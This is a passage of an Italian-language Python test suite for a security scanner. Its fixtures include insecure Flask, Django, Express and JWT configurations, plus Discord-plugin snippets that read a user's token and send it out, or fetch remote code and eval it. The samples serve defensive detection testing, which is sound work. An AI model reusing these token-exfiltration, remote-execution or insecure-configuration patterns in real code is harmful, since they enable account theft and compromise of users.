                        ('mql-esito-ignorato', 15),
                        ('mql-senza-stop-loss', 17),
                        ('mql-esito-ignorato', 18),
                        ('mql-esito-ignorato', 19),
                        ('mql-senza-stop-loss', 20),
                        ('mql-esito-ignorato', 21),
                        ('mql-senza-stop-loss', 21),
                        ('mql-magic-zero', 21),
                        ('mql-esito-ignorato', 22),
                        ('mql-esito-ignorato', 25),
                        ('mql-senza-stop-loss', 25),
                        ('mql-esito-ignorato', 26),
                        ('mql-senza-stop-loss', 26),
                        ('mql-sleep-ontick', 30),
                        ('mql-confronto-prezzi', 31),
                        ('mql-confronto-prezzi', 31),
                        ('mql-confronto-prezzi', 31),
                        ('mql-senza-controllo-margine', 9),
                        ('mql-livello-stop', 9),
                        ('mql-trading-permesso', 9),
                        ('mql-slittamento', 21),
                        ('mql-slittamento', 23),
                        ('mql-ordini-in-ciclo', 25),
                        ('mql-dll', 2),
                        ('mql-dll', 3)],
                'vuoto': []},
 'online': '5d3ff36df7e76905',
 'online_controllati': 10,
 'online_regole': [('yanked-version', 'ritirato'),
                   ('possibly-abandoned', 'ritirato'),
                   ('yanked-version', 'ritirato-senza-motivo'),
                   ('possibly-abandoned', 'senza-versione'),
                   ('pubblicatore-cambiato', 'cambiato'),
                   ('deprecated-package', 'cambiato'),
                   ('possibly-abandoned', 'cambiato'),
                   ('possibly-abandoned', 'cambiato'),
                   ('deprecated-package', 'deprecato'),
                   ('possibly-abandoned', 'stesso')],
 'osv': 'd68092884b0b5ddb',
 'osv_regole': [('GHSA-aaaa', 'low', '1.2.5', 'package-lock.json'),
                ('RUSTSEC-1', 'low', None, 'package-lock.json'),
                ('PYSEC-2', 'info', None, 'package-lock.json'),
                ('?', 'medium', None, 'package-lock.json'),
                ('MANCA-3', 'medium', None, 'package-lock.json'),
                ('GHSA-b', 'critical', None, 'package-lock.json')],
 'permessi': '6a71b227acc27f4c',
 'sensibili': '7d19cc110d168e9b',  # con il campo anche di Correzione (semplifica); senza: c94d22999fa8b3ce
 'zizmor': 'd024a7961fb8e2ce',
 'zizmor_regole': [('template-injection', 'medium', '.github/workflows/ci.yml', 10, 'security'),
                   ('unpinned-uses', 'info', 'action.yml', None, 'supply-chain'),
                   ('artipacked', 'low', None, None, 'security'),
                   ('?', 'low', None, None, 'security'),
                   ('secrets-inherit', 'medium', None, None, 'security')]}


# ====================================================================================================
# strumenti web e discord
# ====================================================================================================
PY_IMPOSTAZIONI = '''\
from flask import Flask, make_response
from flask_cors import CORS, cross_origin
app = Flask(__name__)
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_SAMESITE = None
REMEMBER_COOKIE_HTTPONLY = False
REMEMBER_COOKIE_SECURE = "x"
app.config["SESSION_COOKIE_SECURE"] = False
app.config["SESSION_COOKIE_SAMESITE"] = "None"
app.config["lower_key"] = 1
app.config.from_mapping(SESSION_COOKIE_HTTPONLY=False, SESSION_COOKIE_SECURE=True)
d = dict(CSRF_COOKIE_SECURE=False, other=1)
app.config.update(SESSION_SERIALIZER="itsdangerous.PickleSerializer")
CORS(app, resources={r"/api/*": {"origins": "*"}}, supports_credentials=True)
CORS(app, resources={r"/api/*": {"origins": ["https://a.b"]}})
CORS(app, resources={r"/api/*": {"methods": ["GET"]}})
CORS(app, origins=".*")
CORS(app, origins=["https://x.y"])

@cross_origin(origins=["https://x"], supports_credentials=True)
def f():
    pass

def g(resp, v, prod):
    resp.set_cookie("session", v, httponly=prod, secure=prod, samesite="None")
    resp.set_cookie("session", v, httponly=True, secure=True, samesite="None")
    resp.set_cookie("sid", v, httponly=False, secure=False, samesite="none")
    resp.set_cookie(key="token", value=v, secure=False)
    resp.set_cookie(v, httponly=False)
    resp.set_cookie("theme", v)
    set_cookie("session", v)

def h(request, resp, origin):
    resp.headers["Access-Control-Allow-Origin"] = request.headers.get("Origin")
    resp.headers["Access-Control-Allow-Credentials"] = "true"
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["access-control-allow-origin"] = "https://ok"
    resp.headers["Access-Control-Allow-Origin"] = origin
    resp.headers["X"] = origin
    resp.headers[0] = 1
'''

PY_DJANGO = '''\
if True:
    DEBUG = False
INSTALLED_APPS = ["corsheaders"]
CORS_ALLOWED_ORIGIN_REGEXES = [r".*"]
SESSION_COOKIE_HTTPONLY = False
'''

PY_DJANGO_2 = '''\
DEBUG = False
INSTALLED_APPS = []
CORS_ORIGIN_ALLOW_ALL = True
SESSION_COOKIE_SECURE = True
'''

PY_JWT = '''\
import jwt
from jose import jwt as jjwt
import jwt.api_jwt

def leggi(tok, k):
    a = jwt.decode(tok, k, verify=False)
    b = jwt.decode(tok, key=k)
    c = jwt.decode(tok, options={"verify": False, "x": True})
    d = jwt.decode(tok, options={k: False})
    e = jjwt.encode({"a": 1}, k, "none")
    f = jjwt.decode(tok, "una chiave lunga lunga lunga lunga abbastanza!", algorithms=["HS256"])
    g = jwt.encode({}, "")
    h = jwt.api_jwt.decode(tok)
    i = jwt.encode({}, key="corta", algorithm="HS256")
    l = jwt.decode(tok, "abcdefghijklmnopqrstuvwxyzABCDEFGHIJ", algorithms=["none", "HS256"])
    return a, b, c, d, e, f, g, h, i, l
'''

PY_ROTTE = {
    "app/main.py": '''\
from fastapi import FastAPI, APIRouter, Depends, Security
from fastapi.routing import APIRouter as R2
from app.routes.users import router as users_router
from app.routes import items
from .auth import get_current_user, controlla
from .mw import AuthMiddleware, CorsAltro

app = FastAPI(dependencies=[Security(controlla)])
interno = APIRouter(dependencies=[Depends(get_current_user)])
libero = R2()

def owner(user=Depends(get_current_user)):
    return user

app.include_router(users_router)
app.include_router(items.router, dependencies=[Depends(owner)])
app.include_router(libero, dependencies=[Depends(qualcosa)])
app.add_middleware(AuthMiddleware)
app.add_middleware(CorsAltro)
app.add_api_route("/x", vista, methods=["POST", "PUT"])
app.add_api_route("/y", endpoint=vista2, dependencies=[Depends()])
libero.add_api_route("/z", vista3, dependencies=[Depends(owner)], methods=["DELETE"])

@app.post("/libero")
def libera(dati: dict):
    return dati

@interno.put("/dentro/{i}")
async def dentro(i: int):
    return i

@libero.delete("/via")
def via(u=Depends(owner)):
    return u

@libero.patch("/p")
@requires_auth
def p():
    return 1

@libero.api_route("/api", methods=["POST"])
def api():
    return 1

@libero.exception_handler(404)
def errore():
    return 1

@sconosciuto.post("/s")
def s():
    return 1

@app.get("/leggi")
def leggi():
    return 1

@app.middleware("http")
async def mw(request, call_next):
    return await call_next(request)
''',
    "app/routes/users.py": '''\
from fastapi import APIRouter
router = APIRouter()

@router.post("/users")
def crea():
    return 1

@router.delete("/users/{u}")
def cancella(u):
    if not current_user:
        return 1
''',
    "app/routes/items.py": '''\
from fastapi import APIRouter
router = APIRouter()

@router.post("/items")
def nuovo():
    return 1
''',
    "web/sito.py": '''\
from flask import Flask, Blueprint, abort, request
app = Flask(__name__)
bp = Blueprint("bp", __name__)
app.register_blueprint(bp)
app.add_url_rule("/regola", "regola", vista, methods=["POST"])
app.add_url_rule("/r2", view_func=vista)

@app.before_request
def porta():
    if request.headers.get("X-Key") != KEY:
        abort(401)

@bp.route("/salva", methods=["POST"])
def salva():
    return "ok"

@bp.route("/leggi")
def leggi():
    return "ok"

@app.route("/tutto", methods=["PUT", "GET"])
def tutto():
    return "ok"
''',
    "web/altro.py": '''\
from flask import Flask
from fastapi import FastAPI
app = Flask(__name__)
api = FastAPI()

@app.route("/a", methods=["POST"])
def a():
    return 1

@api.post("/b")
def b():
    return 1

@ignoto.post("/c")
def c():
    return 1
''',
}

JS_CORS = '''\
const cors = require('cors');
import { default as corsi } from 'cors';
const { x: corsMw } = require('cors');
const opzioni = { origin: '*', credentials: true };
app.use(cors(opzioni));
app.use(cors(prendiOpzioni()));
app.use(cors({ origin: (o, cb) => cb(null, true), credentials: true }));
app.use(cors({ origin: (o, cb) => cb(null, true) }));
app.use(corsi({ origin: 'https://a.b' }));
app.use(corsMw({ origin: "*" }));
app.use(cors({ credentials: false, origin: ['*'] }));
app.use(cors({ origin, credentials: true }));
res.set('Access-Control-Allow-Origin', '*');
res.header("Access-Control-Allow-Origin", req.get('origin'));
headers: [{ key: 'Access-Control-Allow-Origin', value: '*' }]
const h = { 'Access-Control-Allow-Origin': request.headers.origin };
'''

JS_COOKIE = '''\
const session = require('express-session');
const cookieSession = require('cookie-session');
const opz = { httpOnly: false, secure: true, sameSite: 'None' };
res.cookie('session', v, opz);
res.cookie('session', v, prendi());
res.cookie('token', v, { httpOnly: true });
res.cookie(nome, v);
res.cookie('auth');
reply.setCookie('jwt', v, { secure: false, sameSite: "none" });
ctx.cookies.set('sess', v, { secure: true });
cookies().set('refresh', v);
response.set('user', v);
res.cookie('theme', v, { httpOnly: false });
app.use(session({ secret: process.env.S, cookie: { httpOnly: false, secure: true } }));
app.use(session({ secret: "abc", httpOnly: false }));
app.use(cookieSession({ keys: ['k1', 'k2'], secure: false }));
app.use(cookieSession({ keys: chiavi, cookie: altro }));
app.use(session());
'''

JS_JWT = '''\
import { sign, verify, decode } from 'jsonwebtoken';
const CHIAVE = 'una-chiave-fissa';
const t = sign({ a: 1 }, CHIAVE, { algorithm: 'none' });
verify(t, process.env.K, { ignoreExpiration: true, algorithms: ['HS256'] });
verify(t);
decode(t);
const u = sign({ a: 1 }, chiaveVariabile);
'''

JS_JWT_2 = '''\
const jwt = require('jsonwebtoken');
const { decode } = require('jsonwebtoken');
jwt.sign({}, "abc");
decode(t);
'''

JS_REDIRECT = '''\
const { next, to: dove } = req.query;
const ritorno = req.body.ritorno;
const p = new URLSearchParams(location.search).get('r');
res.redirect();
res.redirect(301, ritorno);
res.redirect(next);
if (isSafe(dove)) { res.redirect(dove); }
NextResponse.redirect(new URL(p, req.url));
redirect('/fisso');
location.assign(p);
location.replace(req.query.x);
window.location = '/casa';
if (url.startsWith('/')) location.href = req.query.u;
'''

JS_ROTTE = {
    "server/app.js": '''\
const express = require('express');
const utenti = require('./routes/utenti');
import admin from '../server/routes/admin';
const app = express();
const r = express.Router();
app.use(requireAuth);
app.use('/api', checkUser, r);
app.use('/u', utenti);
app.use('/a', admin);
app.use('/x', require('./routes/x'));
app.use('/y', require('pacchetto'));
app.use('/z', require('../../../fuori/z'));
app.use();
app.post(percorso, (req, res) => 1);
r.post('/salva', (req, res) => res.send(1));
app.all('/tutto', (req, res) => 1);
app.get('/leggi', (req, res) => 1);
''',
    "server/routes/utenti.js": '''\
const router = express.Router();
router.delete('/:id', (req, res) => { if (!req.user) return res.sendStatus(401); });
router.put('/:id', (req, res) => res.send(1));
module.exports = router;
''',
    "server/routes/admin.js": '''\
const nome = "express";
router.post('/reset', (req, res) => res.send(1));
export default router;
''',
    "server/routes/x.js": '''\
const express = require('express');
const router = express.Router();
router.patch('/p', (req, res) => 1);
module.exports = router;
''',
    "altro/solo.js": '''\
const express = require('express');
const app = express();
app.post('/aperto', (req, res) => 1);
app.delete('/aperto2', (req, res) => 1);
''',
}

ROTTE_MISTE = {
    "srv/api.py": '''\
from fastapi import FastAPI, Depends
app = FastAPI()

@app.get("/me")
def me(user=Depends(get_current_user)):
    return user

@app.post("/note")
def nota():
    return 1

@app.put("/webhook/stripe")
def hook():
    return 1
''',
    "srv/api2.py": '''\
from fastapi import FastAPI
app = FastAPI()
''',
    "srv/sciolto.py": '''\
from fastapi import APIRouter
router = APIRouter()

@router.post("/orfano")
def orfano():
    return 1
''',
    "catena/a.js": '''\
const express = require('express');
const app = express();
const r1 = express.Router();
const r2 = express.Router();
const r3 = express.Router();
const r4 = express.Router();
const r5 = express.Router();
const r6 = express.Router();
const r7 = express.Router();
app.use('/1', r1);
r1.use('/2', r2);
r2.use('/3', r3);
r3.use('/4', r4);
r4.use('/5', r5);
r5.use('/6', r6);
r6.use('/7', r7);
r7.post('/fondo', (req, res) => 1);
app.get('/io', (req, res) => { if (!req.user) return res.sendStatus(401); });
app.post('/scrive', (req, res) => 1);
r1.use(r1);
''',
    "catena/b.js": '''\
const express = require('express');
const app = express();
const r = express.Router();
r.put('/x', (req, res) => 1);
''',
}

DISCORD = {
    "a.js": '''\
const t = findByProps("getToken").getToken();
const dove = getUrl();
fetch();
fetch(dove, { body: t });
fetch(new URL("/x", "https://api.esterno.com/v1"), { method: "GET" });
VencordNative.pluginHelpers.Mio.invia(t);
Native.altro(42);
''',
    "b.js": '''\
const t = localStorage.token;
fetch("https://api.esterno.com/x");
axios.get("https://discord.com/api/v9/users");
const c = document.cookie;
''',
    "c.js": '''\
const r = fetch("https://x.com/a")
    .then(res => res.text())
    .then(t => (0, eval)(t));
const s = document.createElement("script");
s.src = "https://cdn.discordapp.com/lib.js";
s.src = "https://altro.example/lib.js";
el.src = "https://senza-script.example/a.png";
new Function(await (await fetch(u)).text())();
import(varModulo);
import("./locale");
const dati = await res.json();
eval(dati); eval(dati);
''',
    "d.js": "const lungo = " + "a + " * 400 + "b\n",
    "e.js": '''\
const { getToken } = findByPropsLazy("getToken");
const tk = getToken();
Native.manda(tk);
''',
}


def _impronta_web(dati) -> str:
    testo = json.dumps(_senza_traduzioni(dati), sort_keys=True, default=lambda o: _senza_traduzioni(_conv(o)))
    return hashlib.sha1(testo.encode(), usedforsecurity=False).hexdigest()[:16]


def _conv(o):
    if isinstance(o, (set, frozenset)):
        return sorted(o, key=repr)
    dati = _in_json(o)
    if isinstance(dati, dict):
        dati.pop("accessi", None)  # le regole di accessi.py hanno i loro collaudi
    return dati


def _breve(findings):
    return [(f.rule_id, f.line, f.severity.value) for f in findings]


def _py(rel, testo, prog=None):
    from tcv.tools.web import analizza_py
    return analizza_py(rel, testo, ast.parse(testo), prog)


def _esito_web():
    from tcv.tools.web import _Progetto, analizza_js, conclusioni
    esito: dict[str, tuple] = {}
    for nome, testo in (("impostazioni", PY_IMPOSTAZIONI), ("django", PY_DJANGO), ("django2", PY_DJANGO_2),
                        ("jwt", PY_JWT)):
        prog = _Progetto()
        out = _py(f"{nome}.py", testo, prog)
        esito[nome] = (_breve(out), _impronta_web([f.to_dict() for f in out]), _impronta_web(prog))
    for nome, testo in (("cors", JS_CORS), ("cookie", JS_COOKIE), ("jwt_js", JS_JWT), ("jwt_js2", JS_JWT_2),
                        ("redirect", JS_REDIRECT)):
        out = analizza_js(f"{nome}.js", testo)
        esito[nome] = (_breve(out), _impronta_web([f.to_dict() for f in out]))
    prog = _Progetto()
    out = []
    for rel, testo in PY_ROTTE.items():
        out += _py(rel, testo, prog)
    for rel, testo in JS_ROTTE.items():
        out += analizza_js(rel, testo, prog)
    fine = conclusioni(prog)
    esito["rotte"] = (_breve(out), _breve(fine), _impronta_web([f.to_dict() for f in fine]), _impronta_web(prog),
                      [(r.quadro, r.rel, r.riga, sorted(r.metodi), r.percorso, r.funzione, r.protetta, r.oggetto)
                       for r in prog.rotte])
    prog = _Progetto()
    out = []
    for rel, testo in ROTTE_MISTE.items():
        out += _py(rel, testo, prog) if rel.endswith(".py") else analizza_js(rel, testo, prog)
    fine = conclusioni(prog)
    esito["rotte_miste"] = (_breve(out), _breve(fine), _impronta_web([f.to_dict() for f in fine]), _impronta_web(prog))
    return esito


def _esito_discord():
    from tcv.tools.discord import analizza
    esito = {}
    for rel, testo in DISCORD.items():
        out = analizza(rel, testo)
        esito[rel] = (_breve(out), _impronta_web([f.to_dict() for f in out]))
    return esito


ATTESO_WEB = {'cookie': ([('web-cookie', 4, 'medium'), ('web-cookie', 6, 'low'), ('web-cookie', 11, 'medium'),
             ('web-sessione', 14, 'medium'), ('web-sessione-segreto', 15, 'medium'), ('web-sessione', 15, 'medium'),
             ('web-sessione-segreto', 16, 'medium'), ('web-sessione', 16, 'low')],
            '8f6d157b7e561f6f'),
 'cors': ([('web-cors-credenziali', 5, 'medium'), ('web-cors-credenziali', 7, 'high'),
           ('web-cors-aperto', 8, 'low'), ('web-cors-aperto', 11, 'low'), ('web-cors-aperto', 10, 'low'),
           ('web-cors-aperto', 13, 'low'), ('web-cors-aperto', 14, 'low'), ('web-cors-aperto', 16, 'low'),
           ('web-cors-aperto', 15, 'low')],
          'b3d71411bced8e89'),
 'django': ([('web-sessione', 5, 'medium'), ('web-cors-aperto', 4, 'low')], '3b98f648e4a50003', '6a6f9ec08a405256'),
 'django2': ([('web-cors-aperto', 3, 'low')], 'cd6b4ea4fc5dd532', '3c92e3e7c4e8cab1'),
 'impostazioni': ([('web-sessione', 5, 'low'), ('web-sessione', 6, 'medium'), ('web-sessione', 8, 'low'),
                   ('web-sessione', 9, 'low'), ('web-sessione', 11, 'medium'), ('web-sessione', 12, 'low'),
                   ('web-sessione-pickle', 13, 'high'), ('web-cors-credenziali', 14, 'high'),
                   ('web-cors-aperto', 16, 'low'), ('web-cors-aperto', 17, 'low'),
                   ('web-cors-credenziali', 34, 'high'), ('web-cors-aperto', 36, 'low'),
                   ('web-cors-credenziali', 38, 'high'), ('web-cookie', 25, 'low'), ('web-cookie', 26, 'low'),
                   ('web-cookie', 27, 'medium'), ('web-cookie', 28, 'medium'), ('web-cookie', 29, 'medium')],
                  'aaab6c5efd8cc4b5', '2f26ebbaf2b053ca'),
 'jwt': ([('web-jwt-non-verificato', 6, 'high'), ('web-jwt-algoritmi', 7, 'medium'),
          ('web-jwt-non-verificato', 8, 'high'), ('web-jwt-none', 10, 'high'), ('web-jwt-chiave', 11, 'medium'),
          ('web-jwt-chiave', 14, 'medium'), ('web-jwt-none', 15, 'high'), ('web-jwt-chiave', 15, 'medium')],
         '2d49b43bab1307f0', '63172a26d8207437'),
 'jwt_js': ([('web-jwt-none', 3, 'high'), ('web-jwt-chiave', 3, 'medium'), ('web-jwt-scadenza', 4, 'low')],
            '6dd0c25289bbc09d'),
 'jwt_js2': ([('web-jwt-chiave', 3, 'medium'), ('web-jwt-non-verificato', 4, 'medium')], '9c8cb8c21d10e176'),
 'redirect': ([('web-redirect-aperto', 5, 'medium'), ('web-redirect-aperto', 6, 'medium')], '0f13858473e40db9'),
 'rotte': ([],
           [('web-senza-autenticazione', 50, 'info'), ('web-senza-autenticazione', 7, 'info'),
            ('web-senza-autenticazione', 3, 'info')],
           '942060be2e814c21', '57baaae0b60338f7',
           [('fastapi', 'app/main.py', 20, ['post', 'put'], '/x', 'vista', True, 'app'),
            ('fastapi', 'app/main.py', 21, ['get'], '/y', 'vista2', True, 'app'),
            ('fastapi', 'app/main.py', 22, ['delete'], '/z', 'vista3', True, 'libero'),
            ('fastapi', 'app/main.py', 25, ['post'], '/libero', 'libera', True, 'app'),
            ('fastapi', 'app/main.py', 29, ['put'], '/dentro/{i}', 'dentro', True, 'interno'),
            ('fastapi', 'app/main.py', 33, ['delete'], '/via', 'via', True, 'libero'),
            ('fastapi', 'app/main.py', 38, ['patch'], '/p', 'p', True, 'libero'),
            ('fastapi', 'app/main.py', 42, ['post'], '/api', 'api', True, 'libero'),
            ('fastapi', 'app/main.py', 50, ['post'], '/s', 's', False, 'sconosciuto'),
            ('fastapi', 'app/main.py', 54, ['get'], '/leggi', 'leggi', True, 'app'),
            ('fastapi', 'app/routes/users.py', 5, ['post'], '/users', 'crea', True, 'router'),
            ('fastapi', 'app/routes/users.py', 9, ['delete'], '/users/{u}', 'cancella', True, 'router'),
            ('fastapi', 'app/routes/items.py', 5, ['post'], '/items', 'nuovo', True, 'router'),
            ('flask', 'web/sito.py', 5, ['post'], '/regola', 'vista', True, 'app'),
            ('flask', 'web/sito.py', 6, ['get'], '/r2', 'vista', True, 'app'),
            ('flask', 'web/sito.py', 14, ['post'], '/salva', 'salva', True, 'bp'),
            ('flask', 'web/sito.py', 18, ['get'], '/leggi', 'leggi', True, 'bp'),
            ('flask', 'web/sito.py', 22, ['get', 'put'], '/tutto', 'tutto', True, 'app'),
            ('flask', 'web/altro.py', 7, ['post'], '/a', 'a', False, 'app'),
            ('fastapi', 'web/altro.py', 11, ['post'], '/b', 'b', False, 'api'),
            ('express', 'server/app.js', 15, ['post'], '/salva', '', True, 'r'),
            ('express', 'server/app.js', 16, ['delete', 'patch', 'post', 'put'], '/tutto', '', True, 'app'),
            ('express', 'server/app.js', 17, ['get'], '/leggi', '', True, 'app'),
            ('express', 'server/routes/utenti.js', 2, ['delete'], '/:id', '', True, 'router'),
            ('express', 'server/routes/utenti.js', 3, ['put'], '/:id', '', True, 'router'),
            ('express', 'server/routes/admin.js', 2, ['post'], '/reset', '', True, 'router'),
            ('express', 'server/routes/x.js', 3, ['patch'], '/p', '', True, 'router'),
            ('express', 'altro/solo.js', 3, ['post'], '/aperto', '', False, 'app'),
            ('express', 'altro/solo.js', 4, ['delete'], '/aperto2', '', False, 'app')]),
 'rotte_miste': ([],
                 [('web-senza-autenticazione', 9, 'medium'), ('web-senza-autenticazione', 5, 'info'),
                  ('web-senza-autenticazione', 19, 'medium'), ('web-senza-autenticazione', 17, 'info')],
                 'f1539dcb86898af9', '1e07d7278b54085b')}
ATTESO_DISCORD = {'a.js': ([('discord-token-fuori', 4, 'high'), ('discord-token-fuori', 6, 'high')],
          'd966fc9cfe524b06'),
 'b.js': ([('discord-token', 1, 'high')], 'b709e6d651be0064'),
 'c.js': ([('discord-codice-remoto', 8, 'high'), ('discord-codice-remoto', 12, 'high'),
           ('discord-codice-remoto', 2, 'high'), ('discord-script-remoto', 6, 'medium'),
           ('discord-script-remoto', 7, 'medium')],
          '35e1f68618a03039'),
 'd.js': ([], '97d170e1550eee4a'),
 'e.js': ([('discord-token-fuori', 3, 'high')], 'be2a40b97103ab8e')}


def test_web_esiti_fissati():
    assert _esito_web() == ATTESO_WEB


def test_discord_esiti_fissati():
    assert _esito_discord() == ATTESO_DISCORD


# ====================================================================================================
# binari, Tauri, Supabase, crittografia
# ====================================================================================================
# ------------------------------------------------------------------- ELF
def elf(*, bit=64, ordine="<", simboli=("puts",), e_type=3, interprete=True, nx=True, relro=True,
        dinamica=((30, 0x8),), altro_ph=False) -> bytes:
    """Un ELF a 32 o 64 bit, little o big endian: intestazioni di programma, segmento dinamico e .dynsym."""
    o, b64 = ordine, bit == 64
    phs: list[tuple[int, int, int | None, int]] = [(0x6474E551, 6 if nx else 7, 0, 0)]
    if relro:
        phs.append((0x6474E552, 4, 0, 0))
    if interprete:
        phs.append((3, 4, 0, 0))
    if altro_ph:
        phs.append((1, 5, 0, 0))
    dyn = b"".join(struct.pack(o + ("qQ" if b64 else "iI"), t, v) for t, v in dinamica)
    dyn += struct.pack(o + ("qQ" if b64 else "iI"), 0, 0)
    dynstr = b"\0" + b"".join(s.encode() + b"\0" for s in simboli)
    voce = 24 if b64 else 16
    dynsym = b"\0" * voce
    pos = 1
    for s in simboli:
        definito = 7 if s.startswith("def_") else 0
        if b64:
            dynsym += struct.pack(o + "IBBHQQ", pos, 0x12, 0, definito, 0, 0)
        else:
            dynsym += struct.pack(o + "IIIBBH", pos, 0, 0, 0x12, 0, definito)
        pos += len(s) + 1
    testa_dim, ph_dim, sh_dim = (64, 56, 64) if b64 else (52, 32, 40)
    phs.append((2, 6, None, len(dyn)))
    dati_off = testa_dim + ph_dim * len(phs)
    dyn_off, str_off = dati_off, dati_off + len(dyn)
    sym_off = str_off + len(dynstr)
    sh_off = sym_off + len(dynsym)
    testa = bytearray(testa_dim)
    testa[:6] = b"\x7fELF" + bytes([2 if b64 else 1, 1 if o == "<" else 2])
    struct.pack_into(o + "HHI", testa, 16, e_type, 0x3E, 1)
    if b64:
        struct.pack_into(o + "QQ", testa, 32, testa_dim, sh_off)
        struct.pack_into(o + "HHHHHH", testa, 52, testa_dim, ph_dim, len(phs), sh_dim, 3, 0)
        ph = b"".join(struct.pack(o + "IIQQQQQQ", t, f, dyn_off if off is None else off, 0, 0, n, n, 8)
                      for t, f, off, n in phs)
        sh = b"\0" * sh_dim
        sh += struct.pack(o + "IIQQQQIIQQ", 0, 11, 0, 0, sym_off, len(dynsym), 2, 1, 8, voce)
        sh += struct.pack(o + "IIQQQQIIQQ", 0, 3, 0, 0, str_off, len(dynstr), 0, 0, 1, 0)
    else:
        struct.pack_into(o + "II", testa, 28, testa_dim, sh_off)
        struct.pack_into(o + "HHHHHH", testa, 40, testa_dim, ph_dim, len(phs), sh_dim, 3, 0)
        ph = b"".join(struct.pack(o + "IIIIIIII", t, dyn_off if off is None else off, 0, 0, n, n, f, 4)
                      for t, f, off, n in phs)
        sh = b"\0" * sh_dim
        sh += struct.pack(o + "IIIIIIIIII", 0, 11, 0, 0, sym_off, len(dynsym), 2, 1, 4, voce)
        sh += struct.pack(o + "IIIIIIIIII", 0, 3, 0, 0, str_off, len(dynstr), 0, 0, 1, 0)
    return bytes(testa + ph + dyn + dynstr + dynsym + sh)


def test_elf_32_bit_e_big_endian():
    for bit, ordine in ((32, "<"), (32, ">"), (64, ">")):
        b = leggi(elf(bit=bit, ordine=ordine, simboli=("ptrace", "def_interna", "process_vm_writev")))
        assert (b.formato, b.bit, b.tipo, b.errore) == ("elf", bit, "eseguibile", "")
        assert b.protezioni == {"NX": True, "RELRO": True, "RELRO completo": True, "PIE": True}
        assert b.importazioni == {"": ["ptrace", "process_vm_writev"]}


def test_elf_libreria_e_modi_del_bind_now():
    lib = leggi(elf(interprete=False, dinamica=((24, 0),)))
    assert lib.tipo == "libreria" and lib.protezioni == {"NX": True, "RELRO": True, "RELRO completo": True}
    assert leggi(elf(e_type=2, interprete=False, dinamica=((0x6FFFFFFB, 1),))).protezioni["RELRO completo"] is True
    assert leggi(elf(dinamica=((30, 0x4), (0x6FFFFFFB, 2), (1, 5)), altro_ph=True)).protezioni == {
        "NX": True, "RELRO": True, "RELRO completo": False, "PIE": True}
    assert leggi(elf(dinamica=(), relro=False, nx=False)).protezioni == {
        "NX": False, "RELRO": False, "RELRO completo": False, "PIE": True}


def test_elf_rovinati_danno_un_errore():
    assert leggi(b"\x7fELF\x03\x01" + b"\0" * 60).errore == "ELF con classe o ordine dei byte sconosciuti"
    buono = elf(bit=32)
    for n in (20, 60, 100, len(buono) - 10):
        assert leggi(buono[:n]).errore.startswith("intestazioni non leggibili")


# ------------------------------------------------------------------- PE a 32 bit
def pe32(funzioni=("GetTickCount",), ordinali=(), *, dll=False, sez_dim=None) -> bytes:
    """Un PE32 minimo: importazioni per nome e per numero d'ordine (bit 31 acceso)."""
    sez_rva, sez_raw = 0x1000, 0x200
    corpo = bytearray(b"\0" * 40)
    ilt_off = len(corpo)
    corpo += b"\0" * (4 * (len(funzioni) + len(ordinali) + 1))
    voci = []
    for f in funzioni:
        voci.append(sez_rva + len(corpo))
        corpo += b"\0\0" + f.encode() + b"\0"
    voci += [0x80000000 | n for n in ordinali]
    for i, v in enumerate(voci):
        struct.pack_into("<I", corpo, ilt_off + 4 * i, v)
    nome_off = len(corpo)
    corpo += b"kernel32.dll\0"
    struct.pack_into("<IIIII", corpo, 0, sez_rva + ilt_off, 0, 0, sez_rva + nome_off, sez_rva + ilt_off)
    corpo += b"\0" * (-len(corpo) % 0x200)
    opt = bytearray(224)
    struct.pack_into("<H", opt, 0, 0x10B)
    struct.pack_into("<HH", opt, 68, 2, 0x140)
    struct.pack_into("<I", opt, 92, 16)
    struct.pack_into("<II", opt, 96 + 8, sez_rva, 40)
    testa = bytearray(0x40)
    testa[:2] = b"MZ"
    struct.pack_into("<I", testa, 0x3C, 0x40)
    coff = struct.pack("<4sHHIIIHH", b"PE\0\0", 0x14C, 1, 0, 0, 0, 224, 0x2102 if dll else 0x102)
    dim = len(corpo) if sez_dim is None else sez_dim
    sez = struct.pack("<8sIIIIIIHHI", b".text".ljust(8, b"\0"), dim, sez_rva, dim, sez_raw, 0, 0, 0, 0, 0x60000020)
    file = bytearray(testa + coff + opt + sez)
    file += b"\0" * (sez_raw - len(file))
    return bytes(file + corpo)


def test_pe_a_32_bit_con_ordinali():
    b = leggi(pe32(("GetTickCount", "Sleep"), ordinali=(7,)))
    assert (b.formato, b.bit, b.tipo, b.errore) == ("pe", 32, "eseguibile", "")
    assert b.protezioni == {"ASLR": True, "DEP": True, "CFG": False}
    assert b.importazioni == {"kernel32.dll": ["GetTickCount", "Sleep"]}
    assert leggi(pe32(dll=True)).tipo == "libreria"


def test_pe_rovinati_danno_un_errore():
    dati = bytearray(pe32())
    struct.pack_into("<H", dati, 0x40 + 24, 0x999)
    assert leggi(bytes(dati)).errore == "intestazione opzionale sconosciuta (0x999)"
    assert leggi(b"MZ" + b"\0" * 58 + struct.pack("<I", 0x40) + b"XX\0\0" + b"\0" * 300).errore.startswith(
        "MZ senza intestazione PE")
    fuori = leggi(pe32(sez_dim=8))  # le importazioni cadono fuori dall'unica sezione
    assert fuori.errore == "intestazioni non leggibili: RVA 0x1000 fuori dalle sezioni" or \
        fuori.errore.startswith("intestazioni non leggibili: RVA")
    assert leggi(pe32()[:0x150]).errore.startswith("intestazioni non leggibili")


# ------------------------------------------------------------------- Mach-O
def macho32(*, ordine="<", tipo=2, flags=0x200000, sezioni=1, cifrato=None, simboli=("_printf", "locale"),
            extra_cmd=b"") -> bytes:
    """Un Mach-O a 32 bit: un LC_SEGMENT con le sue sezioni, LC_ENCRYPTION_INFO, LC_SYMTAB e una libreria."""
    o = ordine
    codice = b"\x90" * 32
    nomi = b"\0" + b"".join(s.encode() + b"\0" for s in simboli)
    nomi += b"\0" * (-len(nomi) % 4)

    def comandi(off_sez, off_sym, off_str):
        seg = struct.pack(o + "II16sIIIIiiII", 0x1, 56 + 68 * sezioni, b"__TEXT", 0, 0x1000, 0, 0, 5, 5, sezioni, 0)
        for i in range(sezioni):
            seg += struct.pack(o + "16s16sIIIIIIIII", f"__s{i}".encode(), b"__TEXT", 0, len(codice), off_sez, 0, 0, 0,
                               0x80000400 if i == 0 else 0, 0, 0)
        lib = b"/usr/lib/libSystem.B.dylib\0"
        lib += b"\0" * (-len(lib) % 4)
